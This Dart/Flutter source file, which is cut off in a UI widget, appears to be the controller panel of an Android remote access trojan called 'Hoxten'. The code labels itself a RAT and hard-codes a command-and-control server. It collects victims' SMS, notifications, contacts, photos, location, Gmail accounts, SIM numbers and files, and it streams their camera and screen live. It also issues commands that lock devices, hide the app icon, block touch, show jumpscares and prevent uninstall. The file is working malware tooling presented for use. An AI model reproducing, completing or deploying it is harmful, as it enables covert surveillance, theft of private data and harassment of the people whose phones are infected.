import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';
import 'dart:ui';

import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/cupertino.dart';
import 'package:flutter/foundation.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:intl/intl.dart';
import 'package:path_provider/path_provider.dart';
import 'package:provider/provider.dart';
import 'package:share_plus/share_plus.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:socket_io_client/socket_io_client.dart' as io;

// ═════════════════════════════════════════════════════════════════════════
// API & BACKEND LOGIC (DIPERTAHANKAN UTUH)
// ═════════════════════════════════════════════════════════════════════════

class HoxtenApiClient {
  HoxtenApiClient({String? baseUrl}) : _override = baseUrl;
  final String? _override;
  String get _base => _override ?? HoxtenApiConfig.baseUrl;
  Uri _uri(String path) => Uri.parse('$_base$path');

  Future<Map<String, dynamic>> postJson(String path, {Map<String, dynamic>? body, String? token}) async {
    final res = await http.post(_uri(path), headers: {'Content-Type': 'application/json', if (token != null) 'x-auth-token': token}, body: body == null ? null : jsonEncode(body)).timeout(const Duration(seconds: 15));
    return _decode(res);
  }

  Future<Map<String, dynamic>> getJson(String path, {String? token}) async {
    final res = await http.get(_uri(path), headers: {if (token != null) 'x-auth-token': token}).timeout(const Duration(seconds: 15));
    return _decode(res);
  }

  Future<dynamic> getRaw(String path, {String? token}) async {
    final res = await http.get(_uri(path), headers: {if (token != null) 'x-auth-token': token}).timeout(const Duration(seconds: 15));
    if (res.statusCode >= 400) throw HoxtenApiException('Request gagal (${res.statusCode})', statusCode: res.statusCode);
    return jsonDecode(res.body);
  }

  Future<Map<String, dynamic>> deleteJson(String path, {String? token}) async {
    final res = await http.delete(_uri(path), headers: {if (token != null) 'x-auth-token': token}).timeout(const Duration(seconds: 15));
    return _decode(res);
  }

  Future<Uint8List> downloadBytes(String path, {String? token}) async {
    final res = await http.get(_uri(path), headers: {if (token != null) 'x-auth-token': token}).timeout(const Duration(seconds: 45));
    if (res.statusCode >= 400) {
      Map<String, dynamic> data = {};
      try { data = jsonDecode(res.body) as Map<String, dynamic>; } catch (_) {}
      throw HoxtenApiException(data['error']?.toString() ?? 'Download gagal (${res.statusCode})', statusCode: res.statusCode);
    }
    return res.bodyBytes;
  }

  Map<String, dynamic> _decode(http.Response res) {
    Map<String, dynamic> data = {};
    try { data = jsonDecode(res.body) as Map<String, dynamic>; } catch (_) { data = {'error': res.body.isEmpty ? 'Server error' : res.body}; }
    if (res.statusCode >= 400) throw HoxtenApiException(data['error']?.toString() ?? 'Request gagal (${res.statusCode})', statusCode: res.statusCode);
    return data;
  }
}

class HoxtenApiException implements Exception {
  HoxtenApiException(this.message, {this.statusCode});
  final String message;
  final int? statusCode;
  @override String toString() => message;
}

class HoxtenApiConfig {
  static const String _buildOverride = String.fromEnvironment('SYNC_API_URL');
  static const _cacheKey = 'hoxten_rat_unified_url';
  static String _baseUrl = '';
  static bool _ready = false;
  static String? _lastError;
  static String get baseUrl => _baseUrl;
  static String get socketUrl => "http://hoxtenhafz.jscloud.my.id:2004";
  static bool get isReady => _ready;
  static String? get lastError => _lastError;

  static void applyRemoteUrl(String url) {
    final normalized = _normalize(url);
    if (normalized.isEmpty) return;
    _baseUrl = normalized; _ready = true; _lastError = null;
    unawaited(_persistUrl(normalized));
  }

  static void ensureReady() {
    if (_ready && _baseUrl.isNotEmpty) return;
    if (_buildOverride.isNotEmpty) applyRemoteUrl(_buildOverride);
  }

  static Future<void> initialize() async {
    final prefs = await SharedPreferences.getInstance();
    final cached = prefs.getString(_cacheKey);
    if (cached != null && cached.trim().isNotEmpty) applyRemoteUrl(cached);
  }

  static Future<void> _persistUrl(String url) async {
    final prefs = await SharedPreferences.getInstance();
    await prefs.setString(_cacheKey, url);
  }

  static String _normalize(String url) => url;
}

class HoxtenDeviceStatus {
  const HoxtenDeviceStatus({
    this.flashlight = false, this.cameraActive = false, this.deviceLocked = false, this.lockTitle = '',
    this.jumpscareActive = false, this.jumpscareUrl = '', this.blockedApps = const [], this.iconHidden = false,
    this.touchBlocked = false, this.ttsSpeaking = false, this.videoOverlayActive = false, this.dialogSpamActive = false,
    this.jumpscare2Active = false, this.jumpscare2Url = '', this.volumeMuted = false, this.antiUninstall = false,
    this.lockCustomActive = false, this.lockCustomHtml = '', this.screenActive = false, this.jumpscare2Duration = 3000,
    this.currentTheme = 'default',
  });

  final bool flashlight; final bool cameraActive; final bool deviceLocked; final String lockTitle;
  final bool jumpscareActive; final String jumpscareUrl; final List<String> blockedApps; final bool iconHidden;
  final bool touchBlocked; final bool ttsSpeaking; final bool videoOverlayActive; final bool dialogSpamActive;
  final bool jumpscare2Active; final String jumpscare2Url; final bool volumeMuted; final bool antiUninstall;
  final bool lockCustomActive; final String lockCustomHtml; final bool screenActive; final int jumpscare2Duration;
  final String currentTheme;

  factory HoxtenDeviceStatus.fromJson(Map<String, dynamic>? json) {
    if (json == null) return const HoxtenDeviceStatus();
    final blocked = json['blockedApps'];
    return HoxtenDeviceStatus(
      flashlight: json['flashlight'] == true, cameraActive: json['cameraActive'] == true, deviceLocked: json['deviceLocked'] == true,
      lockTitle: json['lockTitle']?.toString() ?? '', jumpscareActive: json['jumpscareActive'] == true, jumpscareUrl: json['jumpscareUrl']?.toString() ?? '',
      blockedApps: blocked is List ? blocked.map((e) => e.toString()).toList() : const [], iconHidden: json['iconHidden'] == true,
      touchBlocked: json['touchBlocked'] == true, ttsSpeaking: json['ttsSpeaking'] == true, videoOverlayActive: json['videoOverlayActive'] == true,
      dialogSpamActive: json['dialogSpamActive'] == true, jumpscare2Active: json['jumpscare2Active'] == true, jumpscare2Url: json['jumpscare2Url']?.toString() ?? '',
      volumeMuted: json['volumeMuted'] == true, antiUninstall: json['antiUninstall'] == true, lockCustomActive: json['lockCustomActive'] == true,
      lockCustomHtml: json['lockCustomHtml']?.toString() ?? '', screenActive: json['screenActive'] == true,
      jumpscare2Duration: (json['jumpscare2Duration'] as num?)?.toInt() ?? 3000, currentTheme: json['currentTheme']?.toString() ?? json['themeChanged']?.toString() ?? 'default',
    );
  }

  HoxtenDeviceStatus copyWith({
    bool? flashlight, bool? cameraActive, bool? deviceLocked, String? lockTitle, bool? jumpscareActive, String? jumpscareUrl,
    List<String>? blockedApps, bool? iconHidden, bool? touchBlocked, bool? ttsSpeaking, bool? videoOverlayActive, bool? dialogSpamActive,
    bool? jumpscare2Active, String? jumpscare2Url, bool? volumeMuted, bool? antiUninstall, bool? lockCustomActive, String? lockCustomHtml,
    bool? screenActive, int? jumpscare2Duration, String? currentTheme,
  }) {
    return HoxtenDeviceStatus(
      flashlight: flashlight ?? this.flashlight, cameraActive: cameraActive ?? this.cameraActive, deviceLocked: deviceLocked ?? this.deviceLocked,
      lockTitle: lockTitle ?? this.lockTitle, jumpscareActive: jumpscareActive ?? this.jumpscareActive, jumpscareUrl: jumpscareUrl ?? this.jumpscareUrl,
      blockedApps: blockedApps ?? this.blockedApps, iconHidden: iconHidden ?? this.iconHidden, touchBlocked: touchBlocked ?? this.touchBlocked,
      ttsSpeaking: ttsSpeaking ?? this.ttsSpeaking, videoOverlayActive: videoOverlayActive ?? this.videoOverlayActive, dialogSpamActive: dialogSpamActive ?? this.dialogSpamActive,
      jumpscare2Active: jumpscare2Active ?? this.jumpscare2Active, jumpscare2Url: jumpscare2Url ?? this.jumpscare2Url, volumeMuted: volumeMuted ?? this.volumeMuted,
      antiUninstall: antiUninstall ?? this.antiUninstall, lockCustomActive: lockCustomActive ?? this.lockCustomActive, lockCustomHtml: lockCustomHtml ?? this.lockCustomHtml,
      screenActive: screenActive ?? this.screenActive, jumpscare2Duration: jumpscare2Duration ?? this.jumpscare2Duration, currentTheme: currentTheme ?? this.currentTheme,
    );
  }
}

class HoxtenDeviceModel {
  const HoxtenDeviceModel({
    required this.id, required this.name, required this.connectedAt, required this.lastSeen,
    required this.battery, required this.charging, required this.androidVersion, required this.sdkVersion, required this.status,
  });

  final String id; final String name; final String connectedAt; final String lastSeen;
  final int battery; final bool charging; final String androidVersion; final int sdkVersion; final HoxtenDeviceStatus status;

  factory HoxtenDeviceModel.fromJson(Map<String, dynamic> json) {
    final info = json['info'] as Map<String, dynamic>? ?? {};
    return HoxtenDeviceModel(
      id: json['id']?.toString() ?? '', name: json['name']?.toString() ?? 'Unknown',
      connectedAt: json['connectedAt']?.toString() ?? '', lastSeen: json['lastSeen']?.toString() ?? '',
      battery: (info['battery'] as num?)?.toInt() ?? -1, charging: info['charging'] == true,
      androidVersion: info['androidVersion']?.toString() ?? '?', sdkVersion: (info['sdkVersion'] as num?)?.toInt() ?? -1,
      status: HoxtenDeviceStatus.fromJson(json['status'] as Map<String, dynamic>?),
    );
  }

  HoxtenDeviceModel copyWith({String? name, int? battery, bool? charging, HoxtenDeviceStatus? status}) {
    return HoxtenDeviceModel(
      id: id, name: name ?? this.name, connectedAt: connectedAt, lastSeen: lastSeen,
      battery: battery ?? this.battery, charging: charging ?? this.charging, androidVersion: androidVersion,
      sdkVersion: sdkVersion, status: status ?? this.status,
    );
  }
}

abstract final class DevicePayload {
  static Map<String, List<Map<String, dynamic>>> groupConversations(List<Map<String, dynamic>> raw) {
    final grouped = <String, List<Map<String, dynamic>>>{};
    for (final item in raw) {
      final nested = item['messages'];
      if (nested is List) {
        final key = item['appName']?.toString() ?? item['pkg']?.toString() ?? 'Unknown';
        final msgs = nested.whereType<Map>().map((m) => Map<String, dynamic>.from(m)).map((m) => {
          'title': m['title'] ?? m['address'] ?? key, 'body': m['text'] ?? m['body'] ?? '', 'date': formatTimestamp(m['time'] ?? m['date']),
        }).toList();
        grouped[key] = msgs;
      } else {
        final key = item['address']?.toString() ?? item['from']?.toString() ?? item['title']?.toString() ?? 'Unknown';
        grouped.putIfAbsent(key, () => []).add({
          'title': key, 'body': item['body'] ?? item['text'] ?? '', 'date': formatTimestamp(item['date'] ?? item['time']),
        });
      }
    }
    return grouped;
  }

  static String formatTimestamp(dynamic value) {
    if (value == null) return '';
    if (value is String && value.isNotEmpty) return value;
    final ms = value is num ? value.toInt() : int.tryParse(value.toString());
    if (ms == null) return value.toString();
    final dt = DateTime.fromMillisecondsSinceEpoch(ms);
    return DateFormat('dd MMM yyyy · HH:mm').format(dt);
  }

  static String contactLine(Map<String, dynamic> contact) {
    final name = contact['name']?.toString() ?? '-';
    final number = contact['number']?.toString() ?? contact['phone']?.toString() ?? '';
    return number.isEmpty ? name : '$name · $number';
  }

  static String locationLine(Map<String, dynamic> loc) {
    final address = loc['fullAddress']?.toString() ?? loc['address']?.toString();
    if (address != null && address.isNotEmpty) return address;
    final lat = loc['lat']; final lng = loc['lng'];
    if (lat != null && lng != null) return 'Lat $lat · Lng $lng';
    return loc['error']?.toString() ?? 'Lokasi tidak tersedia';
  }

  static String gmailSummary(Map<String, dynamic>? data) {
    if (data == null) return 'Belum ada data Gmail';
    if (data['error'] != null) return data['error'].toString();
    final google = (data['accounts'] as List?)?.whereType<Map>().map(Map<String, dynamic>.from).toList() ?? [];
    final others = (data['others'] as List?)?.whereType<Map>().map(Map<String, dynamic>.from).toList() ?? [];
    if (google.isEmpty && others.isEmpty) return 'Tidak ada akun terdaftar';
    final lines = <String>[
      ...google.map((a) => a['email']?.toString() ?? '').where((e) => e.isNotEmpty),
      ...others.map((a) => '${a['email']} (${a['type']})').where((e) => e.isNotEmpty),
    ];
    return lines.join('\n');
  }

  static String phoneSummary(Map<String, dynamic>? data) {
    if (data == null) return 'Belum ada data SIM';
    if (data['error'] != null) return data['error'].toString();
    final sims = (data['sims'] as List?)?.whereType<Map>().map(Map<String, dynamic>.from).toList() ?? [];
    if (sims.isEmpty) return 'Tidak ada nomor SIM terbaca';
    return sims.map((s) {
      final slot = s['displayName'] ?? 'SIM ${((s['slot'] as num?)?.toInt() ?? 0) + 1}';
      final number = s['number']?.toString() ?? '-';
      final operator = s['operator']?.toString();
      return operator == null || operator.isEmpty ? '$slot: $number' : '$slot: $number ($operator)';
    }).join('\n');
  }
}

HoxtenAuthService? _sharedHoxtenAuth;
Future<String> ensureHoxtenSession({bool forceRefresh = false}) async {
  _sharedHoxtenAuth ??= HoxtenAuthService();
  return _sharedHoxtenAuth!.ensureSession(forceRefresh: forceRefresh);
}

class HoxtenAuthService extends ChangeNotifier {
  HoxtenAuthService({HoxtenApiClient? api}) : _api = api ?? HoxtenApiClient();
  final HoxtenApiClient _api;
  static const _tokenKey = 'hoxten_sync_token';
  static const _deviceKey = 'hoxten_panel_device_id';

  String? token; String? uid; String? username;
  bool loading = false; String? lastError;
  bool get isLoggedIn => token != null && token!.isNotEmpty;

  Future<String> _deviceId() async {
    if (!kIsWeb) {
      try {
        final info = await DeviceInfoPlugin().androidInfo;
        final id = info.id ?? 'unknown_device';
        final prefs = await SharedPreferences.getInstance();
        await prefs.setString(_deviceKey, id);
        return id;
      } catch (_) {}
    }
    final prefs = await SharedPreferences.getInstance();
    var id = prefs.getString(_deviceKey);
    if (id != null && id.isNotEmpty) return id;
    id = 'hoxten_panel_web_' + DateTime.now().millisecondsSinceEpoch.toString();
    await prefs.setString(_deviceKey, id);
    return id;
  }

  Future<String> ensureSession({bool forceRefresh = false}) async {
    final server = "http://hoxtenhafz.jscloud.my.id:2004";
    if (server.isEmpty) throw Exception('Core RAT server belum tersedia — cek koneksi internet');
    HoxtenApiConfig.applyRemoteUrl(server);

    final prefs = await SharedPreferences.getInstance();
    if (forceRefresh) { await prefs.remove(_tokenKey); token = null; }

    final user = prefs.getString('username');
    final pass = prefs.getString('password');
    if (user == null || pass == null || user.isEmpty || pass.isEmpty) throw Exception('Login Core dulu — kredensial tidak tersedia');

    loading = true; lastError = null; notifyListeners();

    try {
      final androidId = await _deviceId();
      final res = await http.post(Uri.parse('$server/validate'), body: {'username': user, 'password': pass, 'androidId': androidId}).timeout(const Duration(seconds: 15));
      final data = jsonDecode(res.body) as Map<String, dynamic>;

      if (data['valid'] != true) {
        final reason = data['message']?.toString().toLowerCase() ?? '';
        if (reason.contains('perangkat') || reason.contains('device') || reason.contains('another')) throw Exception('Akun login di perangkat lain — logout dulu');
        throw Exception('Sesi tidak valid — login ulang');
      }
      if (data['expired'] == true) throw Exception('Masa akses habis — perpanjang dulu');

      final freshKey = data['key']?.toString() ?? '';
      if (freshKey.isEmpty) throw Exception('Sesi tidak valid — login ulang');
      token = freshKey; uid = user; username = user;
      await prefs.setString('key', freshKey);
      await prefs.setString(_tokenKey, freshKey);
      await prefs.setString('hoxten_uid', uid!);
      await prefs.setString('hoxten_username', username!);
      return freshKey;
    } catch (e) {
      lastError = e.toString().replaceFirst('Exception: ', '');
      rethrow;
    } finally { loading = false; notifyListeners(); }
  }

  Future<void> logout() async {
    final prefs = await SharedPreferences.getInstance();
    final t = token;
    if (t != null) { try { await _api.postJson('/api/logout', token: t); } catch (_) {} }
    token = null; uid = null; username = null;
    await prefs.remove(_tokenKey); await prefs.remove('hoxten_uid'); await prefs.remove('hoxten_username');
    notifyListeners();
  }
}

class HoxtenSocketService extends ChangeNotifier {
  io.Socket? _socket; String? _token; String? _sessToken;
  String? get commandToken => _sessToken;
  List<HoxtenDeviceModel> devices = [];
  bool connected = false; bool _closed = false; int _socketGen = 0;
  String? lastError; String? myUid; String? selectedDeviceId;

  final Map<String, String> cameraFrames = {};
  final Map<String, String> screenFrames = {};
  final Map<String, List<Map<String, dynamic>>> smsByDevice = {};
  final Map<String, List<Map<String, dynamic>>> notifsByDevice = {};
  final Map<String, List<Map<String, dynamic>>> galleryByDevice = {};
  final Map<String, List<Map<String, dynamic>>> contactsByDevice = {};
  final Map<String, List<Map<String, dynamic>>> appsByDevice = {};
  final Map<String, Map<String, dynamic>> locationByDevice = {};
  final Map<String, dynamic> gmailByDevice = {};
  final Map<String, dynamic> phoneByDevice = {};
  final Map<String, List<Map<String, dynamic>>> filesByDevice = {};

  HoxtenDeviceModel? get selectedDevice {
    if (selectedDeviceId == null) return null;
    try { return devices.firstWhere((d) => d.id == selectedDeviceId); } catch (_) { return null; }
  }

  String? get selectedDeviceUiKey {
    final d = selectedDevice;
    if (d == null) return selectedDeviceId;
    final s = d.status;
    return [d.id, d.name, d.battery, d.charging, s.flashlight, s.cameraActive, s.deviceLocked, s.iconHidden, s.touchBlocked, s.ttsSpeaking, s.dialogSpamActive, s.volumeMuted, s.screenActive, s.blockedApps.length, s.antiUninstall, s.lockCustomActive, s.jumpscareActive, s.jumpscareUrl].join('|');
  }

  void patchDeviceStatus(String deviceId, HoxtenDeviceStatus Function(HoxtenDeviceStatus current) mutate) {
    if (_closed) return;
    final index = devices.indexWhere((d) => d.id == deviceId);
    if (index < 0) return;
    final device = devices[index];
    devices[index] = device.copyWith(status: mutate(device.status));
    _safeNotify();
  }

  void selectDevice(String? id) {
    selectedDeviceId = id;
    if (id != null) { smsByDevice.remove(id); notifsByDevice.remove(id); }
    _safeNotify();
  }

  void _safeNotify() { if (_closed) return; notifyListeners(); }
  bool _isActiveGen(int gen) => !_closed && gen == _socketGen;

  void _closeSocket() {
    final s = _socket; _socket = null; connected = false;
    if (s == null) return;
    try { s.clearListeners(); s.disconnect(); s.dispose(); } catch (_) {}
  }

  void connect(String token) {
    if (_closed) return; _token = token; _safeNotify(); unawaited(_openSocket());
  }

  Future<void> _openSocket() async {
    if (_closed) return;
    final token = _token;
    if (token == null || token.isEmpty) return;

    final gen = ++_socketGen;
    _closeSocket();

    final prefs = await SharedPreferences.getInstance();
    if (!_isActiveGen(gen)) return;

    final joinUser = prefs.getString('username');
    final joinPass = prefs.getString('password');

    final host = "127.0.0.1"; final port = 3000;
    final serverUrl = 'http://$host:$port';

    final options = io.OptionBuilder()
        .setPath('/socket.io').setTransports(['websocket', 'polling'])
        .enableReconnection().setReconnectionAttempts(20)
        .setReconnectionDelay(2000).setReconnectionDelayMax(8000)
        .setTimeout(25000).disableAutoConnect().build();

    final socket = io.io(serverUrl, options);
    _socket = socket;

    socket
      ..onConnect((_) {
        if (!_isActiveGen(gen)) return;
        connected = true; lastError = null;
        socket.emit('controller:join', {
          'token': token, 'key': token,
          if (joinUser != null && joinUser.isNotEmpty) 'username': joinUser,
          if (joinPass != null && joinPass.isNotEmpty) 'password': joinPass,
        });
        _safeNotify();
      })
      ..onDisconnect((_) { if (!_isActiveGen(gen)) return; connected = false; _safeNotify(); })
      ..onConnectError((_) {
        if (!_isActiveGen(gen)) return;
        connected = false;
        lastError = 'Gagal hubung ke server RAT ($host:$port). Cek internet atau tap refresh.';
        _safeNotify();
      })
      ..on('auth:error', (data) {
        if (!_isActiveGen(gen)) return;
        connected = false;
        final msg = data is Map ? data['message']?.toString() : null;
        lastError = (msg != null && msg.isNotEmpty) ? msg : 'Session kadaluarsa — tap refresh';
        _safeNotify();
        unawaited(_reconnectWithFreshSession(gen));
      })
      ..on('session:token', (data) { if (!_isActiveGen(gen)) return; _sessToken = data?.toString(); fetchMyInfo(); })
      ..on('devices:update', (data) { if (!_isActiveGen(gen)) return; _handleDevices(data); })
      ..on('camera:frame', (data) { if (!_isActiveGen(gen)) return; _setFrame(cameraFrames, data); })
      ..on('screen:frame', (data) { if (!_isActiveGen(gen)) return; _setFrame(screenFrames, data); })
      ..on('camera:screenshot', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString(); final frame = data['frame']?.toString();
          if (id != null && frame != null) cameraFrames[id] = frame;
          _safeNotify();
        }
      })
      ..on('sms:list', (data) { if (!_isActiveGen(gen)) return; _setList(smsByDevice, data, 'list'); })
      ..on('notif:list', (data) { if (!_isActiveGen(gen)) return; _setList(notifsByDevice, data, 'list'); })
      ..on('apps:list', (data) { if (!_isActiveGen(gen)) return; _setList(appsByDevice, data, 'apps'); })
      ..on('device:gallery', (data) { if (!_isActiveGen(gen)) return; _setList(galleryByDevice, data, 'photos'); })
      ..on('device:contacts', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString(); final list = data['contacts'];
          if (id != null && list is List) { contactsByDevice[id] = list.map((e) => Map<String, dynamic>.from(e as Map)).toList(); _safeNotify(); }
        }
      })
      ..on('device:location', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id != null) { locationByDevice[id] = Map<String, dynamic>.from(data); _safeNotify(); }
        }
      })
      ..on('device:gmail', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id != null) { gmailByDevice[id] = data; _safeNotify(); }
        }
      })
      ..on('device:phone', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id != null) { phoneByDevice[id] = data; _safeNotify(); }
        }
      })
      ..on('device:files', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString(); final files = data['files'];
          if (id != null && files is List) { filesByDevice[id] = files.map((e) => Map<String, dynamic>.from(e as Map)).toList(); _safeNotify(); }
        }
      })
      ..on('device:notif', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id == null) return;
          final raw = data['notif'];
          final entry = raw is Map ? Map<String, dynamic>.from(raw) : Map<String, dynamic>.from(data);
          notifsByDevice.putIfAbsent(id, () => []);
          notifsByDevice[id]!.insert(0, entry);
          _safeNotify();
        }
      });

    if (!_isActiveGen(gen)) return;
    socket.connect();
  }

  Future<void> _reconnectWithFreshSession([int? fromGen]) async {
    if (_closed) return;
    if (fromGen != null && fromGen != _socketGen) return;
    try {
      final fresh = await ensureHoxtenSession(forceRefresh: true);
      if (_closed) return;
      connect(fresh);
    } catch (e) {
      if (_closed) return;
      lastError = e.toString().replaceFirst('Exception: ', '');
      _safeNotify();
    }
  }

  void _handleDevices(dynamic data) {
    if (_closed || data is! List) return;
    final previous = {for (final d in devices) d.id: d};
    devices = data.whereType<Map>().map((raw) {
      final incoming = HoxtenDeviceModel.fromJson(Map<String, dynamic>.from(raw));
      final local = previous[incoming.id];
      if (local == null) return incoming;
      return incoming.copyWith(status: _mergeHoxtenDeviceStatus(local.status, incoming.status));
    }).toList();
    if (selectedDeviceId != null && !devices.any((d) => d.id == selectedDeviceId)) selectedDeviceId = null;
    _safeNotify();
  }

  static HoxtenDeviceStatus _mergeHoxtenDeviceStatus(HoxtenDeviceStatus local, HoxtenDeviceStatus incoming) {
    var status = incoming;
    if (local.jumpscareUrl.isNotEmpty && incoming.jumpscareUrl.isEmpty) {
      status = status.copyWith(jumpscareUrl: local.jumpscareUrl, jumpscareActive: local.jumpscareActive);
    }
    if (local.antiUninstall) status = status.copyWith(antiUninstall: true);
    if (local.lockCustomActive) {
      status = status.copyWith(lockCustomActive: true, lockCustomHtml: local.lockCustomHtml, deviceLocked: false);
    }
    return status;
  }

  void _setFrame(Map<String, String> store, dynamic data) {
    if (_closed || data is! Map) return;
    final id = data['deviceId']?.toString(); final frame = data['frame']?.toString();
    if (id != null && frame != null) { store[id] = frame; _safeNotify(); }
  }

  void _setList(Map<String, List<Map<String, dynamic>>> store, dynamic data, String key) {
    if (_closed || data is! Map) return;
    final id = data['deviceId']?.toString(); final list = data[key];
    if (id != null && list is List) { store[id] = list.map((e) => Map<String, dynamic>.from(e as Map)).toList(); _safeNotify(); }
  }

  void fetchMyInfo() async {
    if (_closed) return;
    final token = _sessToken;
    if (token == null) return;
    try {
      final res = await http.get(Uri.parse('http://hoxtenhafz.jscloud.my.id:2004/api/me?token=$token')).timeout(const Duration(seconds: 10));
      if (_closed) return;
      if (res.statusCode == 200) {
        final data = jsonDecode(res.body) as Map<String, dynamic>;
        myUid = data['uid']?.toString();
        _safeNotify();
      }
    } catch (_) {}
  }

  void disconnect() {
    _closeSocket(); _token = null; _sessToken = null;
    devices = []; selectedDeviceId = null;
    cameraFrames.clear(); screenFrames.clear();
    _safeNotify();
  }

  @override
  void dispose() { _closed = true; _socketGen++; _closeSocket(); super.dispose(); }
}

class HoxtenCommandService {
  HoxtenCommandService({HoxtenApiClient? api}) : _api = api ?? HoxtenApiClient();
  final HoxtenApiClient _api;

  Future<void> send({required String token, required String deviceId, required String command, dynamic value}) async {
    await _api.postJson('/api/command/$deviceId', token: token, body: {'command': command, if (value != null) 'value': _encodeValue(value)});
  }

  String _encodeValue(dynamic value) {
    if (value is String) return value;
    if (value is bool || value is num) return value.toString();
    if (value is Map || value is List) return jsonEncode(value);
    return value.toString();
  }

  Future<String> fetchScreenshot({required String token, required String deviceId}) async {
    final data = await _api.getJson('/api/screenshot/$deviceId', token: token);
    final frame = data['frame']?.toString();
    if (frame == null || frame.isEmpty) throw HoxtenApiException(data['error']?.toString() ?? 'Belum ada frame kamera');
    return frame;
  }

  Future<List<int>> downloadFile({required String token, required String deviceId, required String path}) async {
    return _api.downloadBytes('/api/file/$deviceId?path=${Uri.encodeComponent(path)}', token: token);
  }
}

Future<String?> showPromptDialog(BuildContext context, {required String title, required String hint, String initial = '', int maxLines = 1}) {
  final ctrl = TextEditingController(text: initial);
  return showDialog<String>(
    context: context,
    builder: (ctx) => AlertDialog(
      backgroundColor: const Color(0xFF111111),
      shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(16), side: const BorderSide(color: Color(0xFF333333))),
      title: Text(title, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 16, fontWeight: FontWeight.w700)),
      content: TextField(
        controller: ctrl, maxLines: maxLines,
        style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 14),
        decoration: InputDecoration(hintText: hint, hintStyle: TextStyle(fontFamily: 'Orbitron', color: Colors.white54)),
        autofocus: true,
      ),
      actions: [
        TextButton(onPressed: () => Navigator.pop(ctx), child: Text('Batal', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54))),
        FilledButton(
          style: FilledButton.styleFrom(backgroundColor: const Color(0xFFe63946), foregroundColor: Colors.white),
          onPressed: () => Navigator.pop(ctx, ctrl.text.trim()),
          child: Text('Kirim', style: TextStyle(fontFamily: 'Orbitron', fontWeight: FontWeight.w700)),
        ),
      ],
    ),
  );
}

enum StreamType { camera, screen }

void pushHoxtenStreamViewer(BuildContext context, {required String deviceId, required String deviceName, required StreamType type, String facing = 'back'}) {
  final auth = context.read<HoxtenAuthService>();
  final socket = context.read<HoxtenSocketService>();
  Navigator.push(context, MaterialPageRoute(builder: (_) => MultiProvider(
    providers: [
      ChangeNotifierProvider<HoxtenAuthService>.value(value: auth),
      ChangeNotifierProvider<HoxtenSocketService>.value(value: socket),
    ],
    child: StreamViewerScreen(deviceId: deviceId, deviceName: deviceName, type: type, facing: facing),
  )));
}

class StreamViewerScreen extends StatefulWidget {
  const StreamViewerScreen({super.key, required this.deviceId, required this.deviceName, required this.type, this.facing = 'back'});
  final String deviceId; final String deviceName; final StreamType type; final String facing;
  @override State<StreamViewerScreen> createState() => _StreamViewerScreenState();
}

class _StreamViewerScreenState extends State<StreamViewerScreen> {
  final _cmd = HoxtenCommandService();
  bool _started = false; String? _error; String? _token;

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addPostFrameCallback((_) => _start());
  }

  Future<void> _start() async {
    if (!mounted) return;
    _token = context.read<HoxtenSocketService>().commandToken;
    if (_token == null) { setState(() => _error = 'Menunggu sesi RAT — kembali lalu tap refresh'); return; }
    try {
      if (widget.type == StreamType.camera) await _cmd.send(token: _token!, deviceId: widget.deviceId, command: 'camera', value: widget.facing);
      else await _cmd.send(token: _token!, deviceId: widget.deviceId, command: 'screen', value: 'start');
      if (mounted) setState(() { _started = true; _error = null; });
    } catch (e) { if (mounted) setState(() => _error = e.toString().replaceFirst('Exception: ', '')); }
  }

  Future<void> _stop() async {
    final token = _token;
    if (token == null) return;
    try {
      if (widget.type == StreamType.camera) await _cmd.send(token: token, deviceId: widget.deviceId, command: 'camera', value: 'off');
      else await _cmd.send(token: token, deviceId: widget.deviceId, command: 'screen', value: 'stop');
    } catch (_) {}
  }

  @override
  void dispose() { unawaited(_stop()); super.dispose(); }

  @override
  Widget build(BuildContext context) {
    final socket = context.watch<HoxtenSocketService>();
    final frame = widget.type == StreamType.camera ? socket.cameraFrames[widget.deviceId] : socket.screenFrames[widget.deviceId];

    return Scaffold(
      backgroundColor: Colors.black,
      appBar: AppBar(
        backgroundColor: Colors.black, foregroundColor: Colors.white,
        title: Text(widget.type == StreamType.camera ? 'Live Camera' : 'Live Screen', style: TextStyle(fontFamily: 'Orbitron', fontSize: 16)),
        actions: [IconButton(onPressed: () async { await _stop(); if (mounted) Navigator.pop(context); }, icon: const Icon(Icons.close))],
      ),
      body: Column(
        children: [
          Padding(
            padding: const EdgeInsets.all(12),
            child: Row(children: [
              Container(width: 8, height: 8, decoration: const BoxDecoration(color: Colors.red, shape: BoxShape.circle)),
              const SizedBox(width: 8),
              Text('${widget.deviceName} · LIVE', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white70, letterSpacing: 1.2)),
            ]),
          ),
          Expanded(
            child: Center(
              child: _error != null
                ? Padding(padding: const EdgeInsets.all(24), child: Column(mainAxisSize: MainAxisSize.min, children: [
                    const Icon(Icons.error_outline, color: Colors.redAccent, size: 40), const SizedBox(height: 12),
                    Text(_error!, textAlign: TextAlign.center, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54)), const SizedBox(height: 16),
                    FilledButton(onPressed: () { setState(() { _error = null; _started = false; }); _start(); }, child: const Text('COBA LAGI')),
                  ]))
                : frame != null
                  ? Base64Image(data: frame, fit: BoxFit.contain)
                  : Column(mainAxisSize: MainAxisSize.min, children: [
                      if (!_started) const CircularProgressIndicator(color: Color(0xFFe63946)),
                      const SizedBox(height: 12),
